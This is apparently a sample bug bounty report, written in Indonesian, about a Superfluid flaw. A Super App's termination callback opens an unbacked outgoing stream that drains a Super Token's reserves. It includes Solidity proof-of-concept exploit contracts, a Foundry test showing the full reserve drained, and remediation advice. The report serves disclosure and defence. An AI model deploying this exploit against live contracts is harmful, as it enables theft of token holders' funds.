# Unbacked Outgoing Flow via Super App Termination Callback Drains Super Token Reserves

<!-- Contoh laporan bug bounty lengkap (gaya pengajuan Immunefi) mengikuti struktur templates/report.md -->

## Ringkasan

Pada [`ConstantFlowAgreementV1._createFlow`](https://github.com/superfluid-finance/protocol-monorepo/blob/93efbc9/packages/ethereum-contracts/contracts/agreements/ConstantFlowAgreementV1.sol#L433-L458) dan [`_requireAvailableBalance`](https://github.com/superfluid-finance/protocol-monorepo/blob/93efbc9/packages/ethereum-contracts/contracts/agreements/ConstantFlowAgreementV1.sol#L1348-L1363), pemeriksaan saldo pengirim sengaja dilewati ketika eksekusi berada di dalam callback Super App untuk `appCreditToken` yang sama. Pada alur `CREATE_FLOW` dan `UPDATE_FLOW`, pelanggaran batas `appCredit` di akhir callback menyebabkan revert. Namun pada alur `DELETE_FLOW` (`afterAgreementTerminated`), protokol **tidak me-revert** saat `availableBalance` milik Super App menjadi negatif—melainkan hanya men-jail Super App tersebut.

Akibatnya, sebuah Super App dengan callback `afterAgreementTerminated` aktif dapat memanggil `createFlow` ke alamat penyerang dengan `flowRate` raksasa meski saldonya `0`. Status jail tidak menghentikan stream keluar yang baru saja dibuat, sehingga penerima langsung mengakumulasi jutaan Super Token tak berjaminan dalam hitungan detik dan dapat menguras seluruh reserve underlying token melalui `downgrade()`.

## Aset Terdampak

- **Repository:** `superfluid-org/protocol-monorepo` (commit `93efbc9`)
- **Kontrak & Fungsi:**
  - `packages/ethereum-contracts/contracts/agreements/ConstantFlowAgreementV1.sol`:
    - `_createFlow` (baris 433–458)
    - `_updateFlow` (baris 460–486)
    - `_changeFlowToApp` (baris 1056–1219, khususnya penanganan `DELETE_FLOW` baris 1187–1217)
    - `_requireAvailableBalance` (baris 1348–1363)
  - `packages/ethereum-contracts/contracts/agreements/AgreementLibrary.sol`:
    - `callAppAfterCallback` & `_adjustNewAppCreditUsed` (baris 115–184)
- **Jaringan terdampak:** Seluruh deployment Superfluid (`SuperToken` wrapper yang memiliki reserve underlying token, baik pada chain permissionless maupun chain dengan whitelist Super App).

## Severity

- **Rating:** Critical
- **CVSS 3.1:** `9.3` — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:N/I:H/A:H`
  - Pada jaringan permissionless: tidak memerlukan hak istimewa (`PR:N`).
  - Pada jaringan permissioned: memerlukan Super App yang telah terdaftar/ter-whitelist (`PR:L`), atau eksploitasi via app ter-whitelist yang memiliki admin setter / upgrade path.
- **Kategori:** `CWE-840` (Business Logic Errors) / Insufficient Solvency Check During Termination Callback

## Detail Teknis

Ketika pengirim menghapus stream masuk menuju sebuah Super App (`DELETE_FLOW`), urutan eksekusi di `ConstantFlowAgreementV1` berjalan sebagai berikut:

1. `_changeFlowToApp` memanggil `_changeFlow` dengan `flowRate = 0`. Karena stream ditutup, `cbStates.appCreditGranted` bernilai `0` (baris 1094–1115).
2. `AgreementLibrary.callAppAfterCallback` melakukan push callback stack dengan:
   - `callType = ContextDefinitions.CALL_INFO_CALL_TYPE_APP_CALLBACK`
   - `appCreditToken = token`
   - `appCreditGranted = 0`
   Lalu memanggil `afterAgreementTerminated` pada Super App.
3. Di dalam `afterAgreementTerminated`, Super App memanggil `HOST.callAgreementWithContext` ke `CFA.createFlow(token, attacker, HUGE_RATE, "0x")`.
4. Di dalam `_createFlow` -> `_changeFlowToNonApp`, stream baru `App -> attacker` dengan `flowRate = HUGE_RATE` ditulis ke storage dan deposit yang dibutuhkan ditambahkan ke `totalDeposit` milik app.
5. `_createFlow` kemudian memanggil `_requireAvailableBalance(token, App, currentContext)` (baris 457):
   ```solidity
   if (currentContext.callType != ContextDefinitions.CALL_INFO_CALL_TYPE_APP_CALLBACK ||
       address(currentContext.appCreditToken) != address(token)) {
       (int256 availableBalance,,) = token.realtimeBalanceOf(flowSender, currentContext.timestamp);
       if (availableBalance < 0) revert CFA_INSUFFICIENT_BALANCE();
   }
   ```
   Karena `callType == CALL_INFO_CALL_TYPE_APP_CALLBACK` dan `appCreditToken == token`, **pengecekan saldo dilewati sepenuhnya**.
6. Setelah `afterAgreementTerminated` kembali ke `AgreementLibrary.callAppAfterCallback` (baris 152–155), `_adjustNewAppCreditUsed(0, appCreditUsed)` meng-clamp `appCreditUsed` ke `0`. Deposit stream keluar tidak tertutupi `appCredit`, sehingga `realtimeBalanceOf(App)` menjadi sangat negatif.
7. Pada akhir `_changeFlowToApp` (baris 1187–1217):
   ```solidity
   if (availableBalance < 0) {
       if (optype == FlowChangeType.DELETE_FLOW) {
           newCtx = ISuperfluid(msg.sender).jailApp(
               newCtx,
               ISuperApp(flowParams.receiver),
               SuperAppDefinitions.APP_RULE_NO_CRITICAL_RECEIVER_ACCOUNT);
           int256 userDamageAmount = AgreementLibrary.min(-availableBalance, -appCreditDelta);
           token.settleBalance(flowParams.sender, -userDamageAmount);
           token.settleBalance(flowParams.receiver, userDamageAmount);
       } else {
           revert ISuperfluid.APP_RULE(SuperAppDefinitions.APP_RULE_NO_CRITICAL_RECEIVER_ACCOUNT);
       }
   }
   ```
   Karena `optype == FlowChangeType.DELETE_FLOW`, transaksi **tidak di-revert**. App hanya ditandai *jailed* dan `userDamageAmount` dibatasi maksimal sebesar `oldFlowData.owedDeposit` (deposit stream masuk yang bisa sekecil `1 wei` / `minimumDeposit`).
8. **Stream keluar `App -> attacker` tetap aktif.** Walaupun Sentinel melikuidasi stream tersebut beberapa blok kemudian, token yang sudah terakumulasi ke saldo `attacker` sebelum likuidasi tidak ditarik kembali.

## Langkah Reproduksi

1. Deploy `InsolventDrainApp` dengan `drainRate = 3_000_000e18` (3 juta token/detik) dan aktifkan callback terminasi (`activateOnDeleted = true`). Pastikan saldo Super Token milik `InsolventDrainApp` adalah `0`.
2. Dari EOA atau kontrak `Exploiter`, buka stream masuk kecil (`1 wei/detik`) ke `InsolventDrainApp`, lalu langsung panggil `deleteFlow` untuk menutup stream tersebut (dapat dilakukan dalam 1 transaksi).
3. Verifikasi transaksi berhasil tanpa revert:
   - Event `CFA.FlowUpdated(token, app, attacker, 3_000_000e18, ...)` terpancar.
   - Event `Host.Jail(app, 12)` terpancar.
4. Tunggu `>= 1` blok (beberapa detik) hingga saldo real-time `attacker` melampaui total reserve underlying pada kontrak `SuperToken`.
5. Panggil `token.downgrade(underlyingBalance)` dari akun `attacker` untuk menarik 100% underlying token dari reserve.

## Bukti (PoC)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

import {
    ISuperfluid,
    ISuperToken,
    IConstantFlowAgreementV1
} from "@superfluid-finance/ethereum-contracts/contracts/interfaces/superfluid/ISuperfluid.sol";
import { CFASuperAppBase } from "@superfluid-finance/ethereum-contracts/contracts/apps/CFASuperAppBase.sol";
import { SuperTokenV1Library } from "@superfluid-finance/ethereum-contracts/contracts/apps/SuperTokenV1Library.sol";

contract InsolventDrainApp is CFASuperAppBase {
    using SuperTokenV1Library for ISuperToken;

    address public immutable attacker;
    int96 public immutable drainRate;

    constructor(ISuperfluid host_, address attacker_, int96 drainRate_) CFASuperAppBase(host_) {
        attacker = attacker_;
        drainRate = drainRate_;
    }

    function onInFlowDeleted(
        ISuperToken token,
        address,
        int96,
        uint256,
        bytes calldata ctx
    ) internal override returns (bytes memory) {
        // Membuka stream keluar raksasa di dalam termination callback meski saldo app == 0
        return token.createFlowWithCtx(attacker, drainRate, ctx);
    }
}

contract Exploiter {
    using SuperTokenV1Library for ISuperToken;

    function trigger(ISuperToken token, InsolventDrainApp app) external {
        // 1. Buka stream minimum lalu langsung tutup dalam transaksi yang sama
        token.createFlow(address(app), 1);
        token.deleteFlow(address(this), address(app));
    }
}
```

### Contoh Skenario Foundry Test

```solidity
function test_DrainReserveViaTerminationCallback() public {
    // Prasyarat: `superToken` memiliki reserve 100_000e18 underlying milik user lain.
    // `app` terdaftar sebagai Super App dengan saldo 0.
    int96 drainRate = 3_000_000e18; // 3 juta token/detik
    InsolventDrainApp app = new InsolventDrainApp(host, attacker, drainRate);
    // (registrasi app sesuai izin chain: selfRegister atau factory whitelist)

    vm.startPrank(attacker);
    // Beri sedikit saldo untuk deposit stream masuk 1 wei/detik
    underlying.approve(address(superToken), 1e18);
    superToken.upgrade(1e18);

    Exploiter exploiter = new Exploiter();
    superToken.transfer(address(exploiter), 1e18);
    exploiter.trigger(superToken, app);
    vm.stopPrank();

    // App di-jail, namun stream keluar ke attacker tetap aktif
    assertTrue(host.isAppJailed(app));
    (, int96 outRate,,) = cfa.getFlow(superToken, address(app), attacker);
    assertEq(outRate, drainRate);

    // Maju 1 detik -> attacker sudah memiliki 3_000_000e18 Super Token tak berjaminan
    vm.warp(block.timestamp + 1);
    uint256 reserve = underlying.balanceOf(address(superToken));

    vm.prank(attacker);
    superToken.downgrade(reserve);

    // Seluruh reserve Super Token terkuras
    assertEq(underlying.balanceOf(address(superToken)), 0);
}
```

## Dampak

1. **Pengurasan 100% Reserve Super Token:** Penyerang dapat mencetak Super Token tanpa setoran underlying dalam hitungan detik dan langsung menguras seluruh likuiditas reserve (`downgrade()`) untuk semua wrapped Super Token (OPx, ETHx, USDCx, DAIx, dll.).
2. **Insolvensi Pemegang Token & Kerugian LP DEX:** Pemegang Super Token yang sah tidak lagi dapat melakukan `downgrade()`, dan pool AMM/DEX yang menerima swap dari Super Token tak berjaminan menanggung kerugian permanen.
3. **Kerugian Akun Reward / Bailout (`TOGA` / PIC):** Saat Sentinel melikuidasi stream keluar dari Super App yang bangkrut, `SuperfluidToken.makeLiquidationPayoutsV2` masuk ke cabang bailout (`type = 2`) dan membebankan seluruh defisit serta reward likuidasi ke `rewardAccount`.

## Rekomendasi Perbaikan

1. **Enforce saldo saat `DELETE_FLOW` untuk operasi keluar baru di dalam callback:**
   Di `ConstantFlowAgreementV1._requireAvailableBalance` (atau langsung di `_createFlow` / `_updateFlow`), jangan melewati cek saldo apabila callback berasal dari terminasi (`appCreditGranted == 0`), atau pastikan setiap pembukaan/penambahan stream keluar di dalam termination callback memverifikasi `availableBalance >= 0` secara ketat.
2. **Isolasi/batalkan efek callback terminasi yang melanggar solvensi (tanpa membuat `deleteFlow` revert):**
   Apabila sebuah Super App mencoba menambah liabilitas atau menjadi insolven di dalam `afterAgreementTerminated`:
   - Tolak aksi `callAgreementWithContext` yang menciptakan/memperbesar aliran keluar ketika `appCreditGranted == 0` dan saldo app tidak mencukupi (sehingga `afterAgreementTerminated` tetap bisa gagal secara lokal atau ditangani oleh `try/catch` tanpa menggagalkan `deleteFlow` utama, lalu app di-jail dengan keadaan **tidak ada stream keluar baru yang aktif**).
3. **Audit fungsi serupa di GDAv1:**
   Lakukan audit pada [`GeneralDistributionAgreementV1`](https://github.com/superfluid-finance/protocol-monorepo/blob/93efbc9/packages/ethereum-contracts/contracts/agreements/gdav1/GeneralDistributionAgreementV1.sol) (`distributeFlow` di dalam termination callback) untuk memastikan celah pengecekan saldo yang sama tidak terjadi pada GDA pool.

## Catatan

- Seluruh pengujian/verifikasi hanya dilakukan terhadap kode sumber lokal (`protocol-monorepo` commit `93efbc9`) dan tidak dijalankan terhadap jaringan produksi.
